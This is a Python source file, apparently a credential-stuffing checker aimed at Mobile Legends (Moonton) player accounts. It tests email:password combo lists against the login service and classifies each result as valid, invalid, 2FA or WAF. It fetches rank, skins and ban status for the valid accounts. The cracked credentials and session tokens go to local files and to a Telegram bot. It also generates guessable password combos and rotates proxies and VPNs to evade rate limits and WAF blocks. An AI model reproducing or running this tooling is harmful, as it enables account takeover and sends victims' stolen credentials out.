             f" {c(CYAN)}{D_DOT} Bandwidth{W}",  bw_txt),
            (f" {c(GOLD)}{D_DIA} 2FA / OTP{W}",  f"{c(GOLD)}{stats['otp']:>5,}{W}  {c(GRAY)}({o_rate_ck:4.1f}%){W}",
             f" {c(GREEN)}{D_TRI} Speed{W}",    f"{c(GREEN)}{rate:.1f}/s{W}"),
            (f" {c(GRAY)}{D_CDIA} Error{W}",     f"{c(GRAY)}{stats['error']:>5,}{W}  {c(GRAY)}({e_pct:4.1f}%){W}",
             f" {c(GOLD)}{D_DIA} CPM{W}",       f"{c(GOLD)}{cpm:,}{W}"),
            (f" {c(PURPLE)}{D_DOT} WAF Hits{W}", f"{c(PURPLE)}{stats['waf']:>5,}{W}  {c(GRAY)}({stats['waf_solved']:,} ok" + (f" · {stats['waf_blocked']:,} blk" if stats.get('waf_blocked') else "") + f"){W}",
             f" {c(CYAN)}{D_CDIA} Elapsed{W}",  f"{c(WHITE)}{el_short}{W}"),
            (f" {c(CYAN)}o Contexts{W}",         f"{c(WHITE)}{stats['proxy_ctx']:>5,}{W}  {c(GOLD)}{q_str}{W}",
             f" {c(GRAY)}o Proxy{W}",           f"{c(CYAN)}{px_short}{W}"),
        ]
        # Reserve space if terminal height is tight (e.g. 80x24 shows 5 pairs cleanly)
        max_top = 6 if (term_rows - len(out_lines) - 10) >= 6 else 5
        for lk, lv, rk, rv in top_pairs[:max_top]:
            _row2(f"{_pad(lk, 14)}{lv}", f"{_pad(rk, 14)}{rv}")

        # Remaining rows for Bottom Left (TIERS & PEAKS + TOP HITS) and Bottom Right (LIVE FEED)
        avail_bot = term_rows - len(out_lines) - 2  # 1 divider + 1 bottom border
        if avail_bot >= 5:
            _div2()
            # Build Left Bottom rows dynamically to fit avail_bot
            rm, rl, re_, ro = stats['rank_mythic'], stats['rank_legend'], stats['rank_epic'], stats['rank_other']
            r_tot = max(1, rm + rl + re_ + ro)
            def _tier_bar(lbl, cnt, col):
                tp = cnt / r_tot * 100 if (rm + rl + re_ + ro) else 0.0
                bw = max(1, min(10, int(round(tp / 10.0)))) if cnt else 0
                return f" {c(col)}{lbl:<10}{W}{c(WHITE)}{cnt:>3}{W} {c(GRAY)}({tp:4.1f}%){W} {c(col)}{D_SQ * bw}{W}"

            l_rows = [f"{c(GRAY)}{BV}{W} {c(WHITE)}{BD}TIERS & PEAKS{W}"]
            l_rows.extend([
                _tier_bar("Mythic+", rm, GREEN),
                _tier_bar("Legend", rl, GOLD),
                _tier_bar("Epic", re_, PURPLE),
                _tier_bar("Other", ro, RED),
            ])
            if avail_bot >= 9:
                l_rows.extend([
                    f"{_pad(f' {c(GOLD)}{D_DIA} Peak Skins{W}', 17)}{c(GOLD)}{stats['peak_skins'] or 0}{W}",
                    f"{_pad(f' {c(GREEN)}{D_DIA} Peak Level{W}', 17)}{c(GREEN)}Lv {stats['peak_lvl'] or 0}{W}",
                    f"{_pad(f' {c(GRAY)}o WAF Solved{W}', 17)}{c(WHITE)}{stats['waf_solved']}/{stats['waf']}{W}",
                ])
            if avail_bot >= 11:
                l_rows.append(f"{c(GRAY)}{BV}{W} {c(WHITE)}{BD}TOP HITS{W}")
                hits_room = max(1, min(3, avail_bot - len(l_rows)))
                if not _TOP_HITS:
                    l_rows.append(f" {c(GRAY)}No valid hits yet{W}")
                else:
                    for h_ln in _TOP_HITS[:hits_room]:
                        l_rows.append(f" {h_ln}")

            l_rows = l_rows[:avail_bot]
            feed_cap = max(len(l_rows), min(avail_bot, max(5, len(_LIVE_LOGS) + 1)))
            feed_logs = list(_LIVE_LOGS)[-(feed_cap - 1):]
            r_rows = [f"{c(GRAY)}{BV}{W} {c(WHITE)}{BD}LIVE FEED{W}"] + feed_logs
            n_bot = max(len(l_rows), len(r_rows))
            n_bot = min(avail_bot, n_bot)
            for idx_b in range(n_bot):
                lt = l_rows[idx_b] if idx_b < len(l_rows) else ""
                rt = r_rows[idx_b] if idx_b < len(r_rows) else ""
                _row2(lt, rt)
    else:
        # Compact single-column fallback for narrow/short terminals (<68w or <20h)
        out_lines.append(_box_line(
            f"{c(GREEN)}OK:{stats['valid']}{W} {c(RED)}INV:{stats['invalid']}{W} "
            f"{c(GOLD)}2FA:{stats['otp']}{W} {c(GRAY)}ERR:{stats['error']}{W} {c(CYAN)}{rate:.1f}/s{W}",
            W_OUT, BC,
        ))
        out_lines.append(_box_line(
            f"{c(GOLD)}MYT:{stats['rank_mythic']}{W} {c(PURPLE)}WAF:{stats['waf_solved']}/{stats['waf']}{W} "
            f"{c(CYAN)}CTX:{stats['proxy_ctx']}{W} {c(GOLD)}{q_str}{W}",
            W_OUT, BC,
        ))
        avail_c = term_rows - len(out_lines) - 1
        if avail_c >= 3 and _TOP_HITS:
            out_lines.append(_box_line(f"{c(GOLD)}HIT:{W} {_TOP_HITS[0]}", W_OUT, BC))
            avail_c -= 1
        if avail_c >= 3:
            out_lines.append(_box_line(f"{c(GRAY)}{BV}{W} {c(WHITE)}{BD}LIVE FEED{W}", W_OUT, BC))
            avail_c -= 1
            for entry in list(_LIVE_LOGS)[-min(3, avail_c):]:
                out_lines.append(_box_line(entry, W_OUT, BC))

    out_lines.append(f"{c(BC)}{BBL}{BH * (W_OUT - 2)}{BBR}{W}")
    # ponytail: hard height cap ensures frame never scrolls even on tiny terminals
    if len(out_lines) > term_rows:
        out_lines = out_lines[:max(2, term_rows - 1)] + [out_lines[-1]]

    out_buf = "\033[H" + "\n".join(ln + "\033[K" for ln in out_lines) + "\033[J"
    try:
        sys.stdout.write(out_buf)
        sys.stdout.flush()
    except Exception:
        pass

def print_progress():
    if not _TUI_ACTIVE:
        alert = _PERF.maybe_alert()
        if alert:
            p_out(f"  {c(GOLD)}[PERF] {alert}{W}")
    render_dashboard()

def _clean_tui(s) -> str:
    txt = _ANSI_RE.sub('', str(s or ''))
    return txt.replace('\r', ' ').replace('\n', ' ').replace('\t', ' ').strip()

def print_result(rtype, email, password, msg=""):
    idx = stats['checked']
    msg = _clean_tui(msg)
    email_c = _clean_tui(email)
    acc = email_c if len(email_c) <= 15 else (email_c[:12] + "...")
    if rtype == "INVALID":
        _LIVE_LOGS.append(f"{c(GRAY)}{idx:>3}{W} {c(RED)}{S_ERR}{W} {c(GRAY)}{_pad(acc, 15)}{W} {c(RED)}{msg[:18]}{W}")
    elif rtype == "OTP":
        _LIVE_LOGS.append(f"{c(GRAY)}{idx:>3}{W} {c(GOLD)}{S_STAR}{W} {c(WHITE)}{_pad(acc, 15)}{W} {c(GOLD)}2FA {msg[:14]}{W}")
    elif rtype in ("ERR", "WAF", "ERROR"):
        _LIVE_LOGS.append(f"{c(GRAY)}{idx:>3}{W} {c(GRAY)}!{W} {c(GRAY)}{_pad(acc, 15)}{W} {c(GRAY)}{(msg or 'Timeout')[:18]}{W}")
    if not _TUI_ACTIVE:
        p_out(f"  [{rtype}] {email_c}:{_clean_tui(password)} -> {msg}")
    else:
        render_dashboard()

def _extract_ban_reason(info_res) -> str | None:
    if not isinstance(info_res, dict):
        return None
    fd = info_res.get('full_data')
    if isinstance(fd, dict) and fd.get('ban_seen'):
        bi = fd.get('ban_info') or {}
        reason = str(bi.get('reason_name') or 'Banned').strip() or 'Banned'
        dur = " ".join(
            f"{bi[k]}{u}" for k, u in (
                ("endtime_day", "d"), ("endtime_hour", "h"), ("endtime_min", "m"), ("endtime_sec", "s")
            ) if bi.get(k) not in (None, "", 0, "0")
        )
        return f"{reason} ({dur})" if dur else reason
    return None


_INDUK_CFG_CACHE: tuple[float, tuple[str, str]] | None = None


def _induk_lookup_cfg() -> tuple[str, str]:
    """Return (induk_url, agent_token) from process env or cached agent env files so valid lookups stay server-side."""
    global _INDUK_CFG_CACHE
    u_env = (os.environ.get('INDUK_URL') or '').strip().rstrip('/')
    t_env = (os.environ.get('AGENT_TOKEN') or '').strip()
    if u_env.startswith(('http://', 'https://')) and t_env:
        return u_env, t_env
    sig = (
        id(_load_gw_env),
        BASE,
        tuple(
            (os.path.getmtime(p) if os.path.isfile(p) else -1)
            for p in (os.path.join(BASE, '.agent_state', 'agent.env'), os.path.join(BASE, 'token.env'))
        ),
    )
    if _INDUK_CFG_CACHE is not None and _INDUK_CFG_CACHE[0] == sig:
        return _INDUK_CFG_CACHE[1]
    env = _load_gw_env()
    url = (env.get('INDUK_URL') or '').strip().rstrip('/')
    tok = (env.get('AGENT_TOKEN') or '').strip()
    res = (url, tok) if (url.startswith(('http://', 'https://')) and tok) else ('', '')
    _INDUK_CFG_CACHE = (sig, res)
    return res


async def _lookup_valid_info_async(dm, guid_int: int, sess: str, upas: str = "", wid: int = 0, vpn_coord=None, record_stall: bool = True):
    global _lookup_exec
    induk_url, ag_tok = _induk_lookup_cfg()
    if not guid_int or not sess:
        return None
    if induk_url:
        _tlk = time.monotonic()
        try:
            sc, rdata = await asyncio.wait_for(
                _gw_api_call(
                    induk_url, ag_tok, 'POST', '/api/v1/agent/lookup-valid',
                    {'guid': guid_int, 'session': sess, 'upas': upas}, timeout_s=34.0,
                ),
                timeout=36.0,
            )
            if record_stall:
                _PERF.record_stall('lookup', time.monotonic() - _tlk)
            if sc == 200 and isinstance(rdata, dict) and isinstance(rdata.get('info_res'), dict):
                return rdata['info_res']
            if sc != 200:
                _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}Server info HTTP {sc} GUID {guid_int}{W}")
                dbg(f"w{wid} server lookup HTTP {sc} ({guid_int}): {rdata}")
        except asyncio.CancelledError:
            raise
        except Exception as ie:
            if record_stall:
                _PERF.record_stall('lookup', time.monotonic() - _tlk)
            _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}Server info timeout/err GUID {guid_int}: {type(ie).__name__}{W}")
            dbg(f"w{wid} server lookup err ({guid_int}): {ie}")
        # Never fall back to client TCP socket when Induk server lookup is active (prevents host IP leak)
        _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}Full info failed/empty for GUID {guid_int} ({upas.split(':',1)[0]}){W}")
        return None

    # Never open unproxied local TCP sockets to Moonton when running via proxy pool without Induk
    if PROXY_ENABLED:
        dbg(f"w{wid} skipped local info lookup for GUID {guid_int} (PROXY_ENABLED without INDUK_URL)")
        return None

    if vpn_coord is not None:
        if vpn_coord.ovpn_failed:
            return None
        if not vpn_coord.gate.is_set():
            try:
                await asyncio.wait_for(vpn_coord.gate.wait(), timeout=120.0)
            except asyncio.TimeoutError:
                return None
        if vpn_coord.ovpn_failed or (vpn_coord._ovpn_proc is not None and vpn_coord._ovpn_proc.returncode is not None):
            return None

    if not (INFO_OK and dm):
        return None
    _res_info = None
    _lookup_timed_out = False
    loop = asyncio.get_running_loop()
    try:
        if _lookup_exec is None:
            from concurrent.futures import ThreadPoolExecutor
            _lookup_exec = ThreadPoolExecutor(max_workers=32, thread_name_prefix="mlbb_info")
        _tlk = time.monotonic()
        if get_full_upas_info is not None:
            _res_info = await asyncio.wait_for(
                loop.run_in_executor(_lookup_exec, get_full_upas_info, guid_int, sess, dm, upas),
                timeout=28.0,
            )
        else:
            _res_info = await asyncio.wait_for(
                loop.run_in_executor(_lookup_exec, get_player_info, guid_int, sess, dm, 5),
                timeout=28.0,
            )
        if record_stall:
            _PERF.record_stall('lookup', time.monotonic() - _tlk)
    except Exception as ie:
        _lookup_timed_out = True
        _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}Full info timeout/err GUID {guid_int}: {type(ie).__name__}{W}")
        dbg(f"w{wid} lookup err ({guid_int}): {ie}")
    if _res_info is None and _check_account_ban is not None:
        if vpn_coord is not None and (vpn_coord.ovpn_failed or not vpn_coord.gate.is_set()):
            return None
        try:
            _b_dl = time.monotonic() + 5.0
            _b_ok, _bi_fb, _ = await asyncio.wait_for(
                loop.run_in_executor(_lookup_exec, _check_account_ban, guid_int, sess, dm, "and", _b_dl),
                timeout=6.0,
            )
            if _b_ok:
                return {"status": "success", "full_data": {"ban_seen": True, "ban_info": _bi_fb}}
        except Exception:
            pass
    if _res_info is None:
        _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}Full info failed/empty for GUID {guid_int} ({upas.split(':',1)[0]}){W}")
    return _res_info


def _checked_plus_pending() -> int:
    return int(stats.get('checked') or 0) + int(stats.get('lookup_pending') or 0)


async def handle_result(kind: str, res_data: dict, user: str, passw: str, dec_d: dict, info_res=None) -> str | None:
    iso_time = now()
    if kind == 'VALID':
        ban_reason = _extract_ban_reason(info_res)
        if ban_reason:
            append_line(FILES['INVALID'], f"{user}:{passw}|BANNED:{ban_reason}|{iso_time}")
            stats['invalid'] += 1
            print_result('INVALID', user, passw, f"BANNED ({ban_reason})")
            return None
        guid = dec_d.get('guid', '')
        sess = dec_d.get('session', '')
        name = dec_d.get('name', '')
        bi_i = info_res.get('data', {}).get('basic_info', {}) if info_res and info_res.get('status') == 'success' else {}
        gi_i = info_res.get('data', {}).get('game_info', {}) if info_res and info_res.get('status') == 'success' else {}
        gid_s = f"{bi_i.get('player_id')}({bi_i.get('server')})" if bi_i.get('player_id') and bi_i.get('player_id') != 'Unknown' else ''
        extra_tag = f"|ID:{gid_s}|Skin:{bi_i.get('skin_count', 0)}|Rank:{gi_i.get('current_rank', 'Unknown')}" if gid_s else (
            "|WARN:BanUnchecked" if ((INFO_OK or bool(_induk_lookup_cfg()[0])) and guid and sess and info_res is None) else ""
        )
        append_line(FILES['VALID'], f"{user}:{passw}|{sess}|{guid}|{name}|{iso_time}{extra_tag}")
        full_card = info_res.get('full_card') if isinstance(info_res, dict) else None
        if full_card:
            append_line(FILES['FULL'], full_card.rstrip('\n'))
            bucket = str(info_res.get('collector_bucket') or '').strip()
            if bucket:
                col_dir = os.path.join(OUTPUT_DIR, 'full_info_by_collector')
                try:
                    os.makedirs(col_dir, exist_ok=True)
                    with open(os.path.join(col_dir, bucket), 'a', encoding='utf-8') as f_col:
                        f_col.write(full_card.rstrip('\n') + '\n')
                except OSError as e_col:
                    dbg(f"collector write err ({bucket}): {e_col}")
        stats['valid'] += 1
        print_hit(user, passw, dec_d, info_res)
        ci_i = info_res.get('data', {}).get('collector_info', {}) if isinstance(info_res, dict) else {}
        col_s = ci_i.get('collector_tier', '')
        extra_tg = f"\nID: <code>{esc_html(gid_s)}</code> · Skin: {bi_i.get('skin_count', 0)} · {esc_html(gi_i.get('current_rank', ''))}" if gid_s else ""
        if col_s:
            extra_tg += f"\nCollector: {esc_html(col_s)}"
        return (
            f"✅ <b>VALID</b>\n"
            f"<code>{esc_html(user)}:{esc_html(passw)}</code>\n"
            f"Session: <code>{esc_html(sess)}</code>\n"
            f"GUID: {esc_html(guid)} · {esc_html(name)}{extra_tg}"
        )
    elif kind == 'OTP':
        _raw_data = res_data.get('data')
        masked_email = (
            dec_d.get('email') or res_data.get('email')
            or (_raw_data if isinstance(_raw_data, str) and '@' in _raw_data else None)
            or (_raw_data.get('email') if isinstance(_raw_data, dict) else None)
            or '?'
        )
        append_line(FILES['OTP'], f"{user}:{passw}|{masked_email}|{iso_time}")
        stats['otp'] += 1
        print_result('OTP', user, passw, f"Email: {masked_email}")
        return f"🔑 <b>2FA / OTP</b>\n<code>{esc_html(user)}:{esc_html(passw)}</code>\nEmail: {esc_html(masked_email)}"
    elif kind == 'INVALID':
        append_line(FILES['INVALID'], f"{user}:{passw}|{iso_time}")
        stats['invalid'] += 1
        print_result('INVALID', user, passw, res_data.get('message', 'Wrong pass'))
        return None
    else:
        why = res_data.get('message', kind)
        append_line(FILES['ERR'], f"{user}:{passw}|{why}|{iso_time}")
        stats['error'] += 1
        print_result('ERR', user, passw, why)
        return None


async def _valid_lookup_worker(valid_lookup_q: asyncio.Queue, dm, wid: int = 0, vpn_coord=None) -> None:
    """Dedicated background consumer for VALID info/ban lookups so browser workers stay non-blocking."""
    while True:
        res_data, u, pw, dec_d = await valid_lookup_q.get()
        tg_msg = None
        handled = False
        pending_dec = False
        try:
            dec_d = dec_d if isinstance(dec_d, dict) else {}
            guid = dec_d.get('guid', '')
            sess = dec_d.get('session', '')
            guid_int = int(guid) if str(guid).isdigit() else 0
            try:
                info_res = await _lookup_valid_info_async(dm, guid_int, sess, f"{u}:{pw}", wid=wid, vpn_coord=vpn_coord, record_stall=False)
            except asyncio.CancelledError:
                raise
            except Exception as ex:
                dbg(f"lookup worker err ({u}): {ex}")
                info_res = None
            stats['checked'] += 1
            stats['lookup_pending'] = max(0, int(stats.get('lookup_pending') or 0) - 1)
            pending_dec = True
            handled = True
            try:
                tg_msg = await handle_result('VALID', res_data, u, pw, dec_d, info_res=info_res)
            except Exception as he:
                dbg(f"lookup handle_result err ({u}): {he}")
                tg_msg = None
            print_progress()
            if tg_msg:
                try:
                    await send_tg(tg_msg)
                except asyncio.CancelledError:
                    raise
                except Exception as te:
                    dbg(f"lookup send_tg err ({u}): {te}")
        except asyncio.CancelledError:
            if not handled:
                try:
                    valid_lookup_q.put_nowait((res_data, u, pw, dec_d))
                except Exception:
                    pass
            raise
        except Exception as ex:
            dbg(f"lookup outer err ({u}): {ex}")
        finally:
            if not pending_dec:
                stats['lookup_pending'] = max(0, int(stats.get('lookup_pending') or 0) - 1)
            valid_lookup_q.task_done()


def print_hit(email, password, d, info=None):
    idx = stats['checked']
    bi, gi, ci = {}, {}, {}
    if info and info.get('status') == 'success':
        bi = info.get('data', {}).get('basic_info', {})
        gi = info.get('data', {}).get('game_info', {})
        ci = info.get('data', {}).get('collector_info', {})

    rank = _clean_tui(gi.get('current_rank', '') or '')
    r_low = rank.lower()
    if 'mythic' in r_low: stats['rank_mythic'] += 1
    elif 'legend' in r_low: stats['rank_legend'] += 1
    elif 'epic' in r_low: stats['rank_epic'] += 1
    else: stats['rank_other'] += 1

    try:
        lvl = int(bi.get('level') or 0)
        if lvl > stats['peak_lvl']: stats['peak_lvl'] = lvl
    except (ValueError, TypeError):
        lvl = 0
    try:
        skins = int(bi.get('skin_count') or 0)
        if skins > stats['peak_skins']: stats['peak_skins'] = skins
    except (ValueError, TypeError):
        skins = 0

    pid, srv = _clean_tui(bi.get('player_id') or ''), _clean_tui(bi.get('server') or '')
    id_str = f"ID:{pid}({srv})" if pid and pid != 'Unknown' else ''
    tier_label = _clean_tui(ci.get('collector_tier', '') or 'VALID') or 'VALID'
    email_c = _clean_tui(email)
    acc = email_c if len(email_c) <= 15 else (email_c[:12] + "...")
    detail = f"{id_str} {skins}Sk {rank or ''}".strip() if id_str else (f"Lv{lvl} {skins}Skins" if (lvl or skins) else tier_label)
    feed_det = f"{pid} {skins}Sk {rank or ''}".strip() if id_str else detail
    _LIVE_LOGS.append(f"{c(GRAY)}{idx:>3}{W} {c(GREEN)}{S_OK}{W} {c(WHITE)}{_pad(acc, 15)}{W} {c(GOLD)}{feed_det[:18]}{W}")
    u_short = email_c if len(email_c) <= 14 else (email_c[:11] + "...")
    _TOP_HITS.insert(0, f"{c(CYAN)}Lv{lvl:<3}{W} {c(WHITE)}{_pad(u_short, 14)}{W} {c(GOLD)}{skins}Sk {(rank or tier_label)[:7]}{W}")
    del _TOP_HITS[5:]

    if not _TUI_ACTIVE:
        p_out(f"  [HIT] {email_c}:{_clean_tui(password)} ({detail})")
    else:
        render_dashboard(force=True)

# ── Cryptography & Payload Parsing (checker.js 1:1) ─────────────────────────
def decrypt_payload(b64_str: str) -> str:
    """1:1 port of decryptPayload from checker.js.
    
    Moonton ciphertext format:
      - last byte = added padding count (custom scheme, not standard PKCS7:
        flag byte appended after ciphertext)
      - body = raw[:-1] (AES ciphertext without flag byte)
      - after decrypt: strip (16 - flag) % 16 trailing bytes
    Guard: ensure body length is a multiple of 16 before decrypt.
    """
    try:
        if not b64_str:
            return ""
        raw = base64.b64decode(b64_str)
        if len(raw) < 2:
            return ""
        flag = raw[-1]           # last byte = padding count hint
        if flag > 16:
            return ""
        body = raw[:-1]          # remainder = pure ciphertext
        # AES-CBC ciphertext must be a multiple of 16 bytes
        if len(body) == 0 or len(body) % 16 != 0:
            dbg(f"decrypt_payload: bad body length {len(body)}")
            return ""
        cipher = AES.new(AES_KEY, AES.MODE_CBC, iv=b'\x00' * 16)
        pt = cipher.decrypt(body)
        # Compute how many padding bytes to trim
        pad_cut = (16 - flag) % 16
        n = len(pt) - pad_cut
        if n <= 0:
            dbg(f"decrypt_payload: pad_cut {pad_cut} >= plaintext len {len(pt)}")
            return ""
        return pt[:n].decode('utf-8', errors='ignore')
    except Exception as e:
        dbg(f"decrypt_payload error: {e}")
        return ""

def classify(j: dict | None) -> str:
    """Classify response status based on Moonton error codes."""
    if not j:
        return 'WAF'
    if j.get('__waf'):
        return 'WAF'
    
    code = j.get('code')
    msg  = str(j.get('message', ''))
    
    if code == 0 and not isinstance(code, bool):
        return 'VALID'
    # ponytail: 1004 & 1087 are invalid; avoid loose 'Email' in msg false positives
    if code in (1002, 1004, 1005, 1087) or re.search(r'PasswdError|LoginPwd_Fail|PwdError|wrong_pass|account.*not.*exist', msg, re.I):
        return 'INVALID'
    if code in (1086, 1065) or re.search(r'SendEmail|EmailCode|TwoFactor|VerifyEmail', msg, re.I):
        return 'OTP'
    if code in (1036, -2) or re.search(r'FailedTooMuch|TooMuch', msg, re.I):
        return 'RATE'
    return 'UNKNOWN'

# ── File Output & Telegram Alerts ───────────────────────────────────────────
def append_line(filename: str, line: str):
    try:
        os.makedirs(OUTPUT_DIR, exist_ok=True)
        path = os.path.join(OUTPUT_DIR, filename)
        with open(path, 'a', encoding='utf-8') as f:
            f.write(line + '\n')
    except OSError as e:
        dbg(f"append_line({filename}) error: {e}")

def esc_html(s: str) -> str:
    return str(s).replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')

async def send_tg(text: str):
    if not TG_ON:
        return
    try:
        url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
        payload = json.dumps({'chat_id': TG_CHAT, 'text': text, 'parse_mode': 'HTML'}).encode('utf-8')
        req = urllib.request.Request(url, data=payload, headers={'Content-Type': 'application/json'})
        loop = asyncio.get_running_loop()
        def _post_tg():
            with urllib.request.urlopen(req, timeout=8) as r:
                r.read()
        await loop.run_in_executor(None, _post_tg)
    except Exception:
        pass

def _norm_combo_key(u: str, p: str) -> str:
    return f"{u.strip().lower()}:{p}"

def _extract_done_norm_key(line: str, fn: str) -> str:
    line = line.strip()
    if not line or line.startswith('#'):
        return ''
    if fn == '.done_valid.txt':
        up = line.split('|', 1)[0].strip()
    else:
        m_ts = re.search(r'\|\d{4}-\d{2}-\d{2}[T ]', line)
        if m_ts:
            prefix = line[:m_ts.start()]
            if fn == FILES['VALID']:
                m_val = re.search(r'\|[A-Za-z0-9+/=_-]{8,}\|\d+\|', prefix)
                if m_val:
                    up = prefix[:m_val.start()].strip()
                else:
                    up = prefix.rsplit('|', 3)[0].strip() if prefix.count('|') >= 3 else prefix.split('|', 1)[0].strip()
            elif fn in (FILES['OTP'], FILES['ERR']):
                up = prefix.rsplit('|', 1)[0].strip()
            else:
                if '|BANNED:' in prefix:
                    prefix = prefix.rsplit('|BANNED:', 1)[0]
                up = prefix.strip()
        else:
            up = line.split('|', 1)[0].strip()
    if ':' in up:
        cu, cp = up.split(':', 1)
        return _norm_combo_key(cu, cp)
    return up.lower()

def load_done() -> set[str]:
    """Resume: collect already-processed user:pass pairs from output files."""
    done = set()
    for fn in (FILES['VALID'], FILES['OTP'], FILES['INVALID'], '.done_valid.txt'):
        fp = os.path.join(OUTPUT_DIR, fn)
        if os.path.exists(fp):
            try:
                with open(fp, 'r', encoding='utf-8-sig', errors='ignore') as f:
                    for line in f:
                        nk = _extract_done_norm_key(line, fn)
                        if nk:
                            done.add(nk)
            except Exception:
                pass
    return done

def _prepare_err_recheck(err_map: dict[str, tuple[str, str]], done_set: set[str], combo_q, acct_retries: dict) -> int:
    """Re-queue errored/WAF-unsolved accounts once at end of file and prune stale err.txt lines."""
    retry_items = [(k, pair) for k, pair in err_map.items() if k not in done_set]
    err_map.clear()
    acct_retries.clear()
    if not retry_items:
        return 0
    retry_keys = {k for k, _ in retry_items}
    err_fp = os.path.join(OUTPUT_DIR, FILES['ERR'])
    if os.path.exists(err_fp):
        try:
            with open(err_fp, 'r', encoding='utf-8-sig', errors='ignore') as f:
                kept = [ln for ln in f if _extract_done_norm_key(ln, FILES['ERR']) not in retry_keys]
            tmp_fp = f"{err_fp}.tmp.{os.getpid()}"
            with open(tmp_fp, 'w', encoding='utf-8') as f:
                f.writelines(kept)
            os.replace(tmp_fp, err_fp)
        except OSError as e:
            dbg(f"_prepare_err_recheck strip err.txt error: {e}")
    n = len(retry_items)
    stats['checked'] = max(0, int(stats.get('checked') or 0) - n)
    stats['error'] = max(0, int(stats.get('error') or 0) - n)
    for _, pair in retry_items:
        combo_q.put_nowait(pair)
    return n

def load_combos(path: str) -> list[tuple[str, str]]:
    out = []
    seen = set()
    if not os.path.exists(path):
        p_out(f"{R}[!] File not found: {path}{W}")
        sys.exit(1)
    with open(path, 'r', encoding='utf-8-sig', errors='ignore') as f:
        for ln in f:
            ln = ln.strip()
            if not ln or ln.startswith('#'):
                continue
            if ':' in ln:
                u, p = ln.split(':', 1)
                u, p = u.strip(), p.strip()
                if not u or not p:
                    continue
            else:
                continue
            k = _norm_combo_key(u, p)
            if k not in seen:
                seen.add(k)
                out.append((u, p))
    return out

# ── Multinational Names & Combo Generator (checker.js 1:1) ───────────────────
FALLBACK_NAMES = [
    'Yilmaz','Kaya','Demir','Celik','Sahin','Yildiz','Ozturk','Aydin','Ozdemir','Arslan',
    'Reyes','Santos','Cruz','Bautista','Garcia','Torres','Mendoza','Rivera','Flores','Gonzales',
    'Cahyo','Dinda','Gilang','Imam','Rinto','Sutarman','Wawan','Yayan','Putera','Hilman',
    'Sombat','Thawin','Saran','Tongdee','Noppadon','Suwimon','Praew','Teerayut','Natchaya','Supawadee',
    'Sokun','Veasna','Chantrea','Sothea','Roeun','Sambath','Visal','Dara','Koaung','Reaksmey',
    'Vuong','Thao','Viet','Binh','Truong','Duong','Luu','Tinh','Phung','Thien',
    'Ivanov','Smirnov','Kuznetsov','Popov','Sokolov','Lebedev','Kozlov','Morozov','Petrov','Volkov',
    'Rossi','Russo','Ferrari','Esposito','Bianchi','Romano','Colombo','Ricci','Marino','Moretti',
    'Silva','Souza','Oliveira','Pereira','Lima','Carvalho','Almeida','Ferreira','Rodrigues','Gomes',
    'Tyler','Steven','Gordon','Morgan','Bradley','Wallace','Harrison','Wilson','Douglas','Franklin',
    'Zulaikha','Maisarah','Saidatul','Rosnani','Noraini','Mastura','Zainal','Luqman','Azlan','Danial',
    'Aungsoe','Kyawzaw','Minkhant','Htutwin','Nandar','Zawwin','Shoon','Pwint','Thurakyaw','Minthu'
]

PREFIXES = ['the', 'The', 'its', 'Its', 'itss', 'real', 'mr', 'pro', 'king']
SUFFIXES = [
    '0','1','2','3','4','5','6','7','8','9','01','02','03','04','05','06','07','08','09','10',
    '11','12','13','14','15','16','17','18','19','20','21','22','23','24','25','26','27','28','29','30',
    '31','32','33','34','35','36','37','38','39','40','41','42','43','44','45','46','47','48','49','50',
    '100','123','143','321','404','420','515','520','666','777','888','999','1234','2020','2021',
    '2022','2023','2024','2025','2026','13579','24680','6969'
]

cached_names = None

def load_names() -> list[str]:
    global cached_names
    if cached_names:
        return cached_names
    candidates = [
        os.path.join(BASE, 'nama_10000.txt'),
        os.path.join(PROJECT_ROOT, 'Base', 'nama_10000.txt'),
        'nama_10000.txt'
    ]
    raw_list = []
    for p in candidates:
        if os.path.exists(p):
            try:
                with open(p, 'r', encoding='utf-8', errors='ignore') as f:
                    for line in f:
                        s = line.strip()
                        s = re.sub(r'[^a-zA-Z]', '', s)
                        if 2 <= len(s) <= 16:
                            raw_list.append(s[0].upper() + s[1:].lower())
                if len(raw_list) >= 500:
                    break
            except Exception:
                pass
    combined = list(dict.fromkeys(raw_list + FALLBACK_NAMES))
    cached_names = combined if combined else FALLBACK_NAMES
    return cached_names

def gen_pass(user: str) -> str:
    if not user:
        return user
    return user[0].upper() + user[1:].lower()

def random_username(names: list[str]) -> tuple[str, bool]:
    r_type = random.random()
    is_pfx = False
    if r_type < 0.78:
        user = random.choice(names) + random.choice(SUFFIXES)
    elif r_type < 0.88:
        is_pfx = True
        user = random.choice(PREFIXES) + random.choice(names)
        if random.random() < 0.3:
            user += random.choice(SUFFIXES)
    elif r_type < 0.94:
        n = random.choice(names)
        user = (n + n.lower()) if random.random() < 0.5 else (n + random.choice(names))
        if random.random() < 0.5:
            user += random.choice(SUFFIXES)
    else:
        user = random.choice(names) + str(random.randint(1, 999))

    r_case = random.random()
    if r_case < 0.15:
        user = user.upper()
    elif r_case < 0.35:
        user = user.lower()

    return user, is_pfx

def generate_combo(count: int) -> str:
    names = load_names()
    gen_dir = os.path.join(BASE, 'gen')
    os.makedirs(gen_dir, exist_ok=True)
    out_file = os.path.join(gen_dir, f"gen_{int(time.time()*1000)}.txt")
    seen = set()
    lines = []

    while len(lines) < count:
        user, is_pfx = random_username(names)
        key = user.lower()
        if key in seen:
            continue
        seen.add(key)
        pw = gen_pass(user)
        if is_pfx and random.random() < 0.35 and not pw.endswith('123'):
            pw += '123'
        elif random.random() < 0.06:
            pw += str(random.randint(10, 99))
        lines.append(f"{user}:{pw}")

    with open(out_file, 'w', encoding='utf-8') as f:
        f.write('\n'.join(lines) + '\n')
    p_out(f"{c(GREEN)}[*] Generated {len(lines):,} combos (from {len(names)} name pool) → {shortpath(out_file)}{W}")
    return out_file

# ── DataImpulse Proxy & Region Rotation (checker.js 1:1) ─────────────────────
# Order: Asia-SEA regions first (most stable for MLBB), then the rest
# Exclude countries that always return ERR_TUNNEL (AF, AX, AL, DZ, AD, AI, AO, etc.)
